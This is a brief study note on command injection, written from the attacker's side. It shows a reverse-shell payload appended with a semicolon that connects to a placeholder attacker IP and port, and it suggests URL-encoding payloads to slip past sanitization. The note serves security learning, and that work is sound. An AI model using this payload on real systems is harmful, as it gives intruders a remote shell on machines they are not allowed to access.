# [Command Injection](https://docs.google.com/document/d/13MxZrAe8bdzZmvmhtXJDuMg3ovZs358eHBzEGmS-B7g/edit)
  > Command injection allows a user to enter, prepend or append an executable command to unsanitized input.  It happens all the time.

* The simplest form of command injection is by using a search bar and appending a `;` followed by the command(s) you wish to run. 
  * for example appending `;/bin/bash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1` will connect back to your listener. 

* If inputs are sanitized, there is still potential for you to URL encode your payload then test to see if it will work. 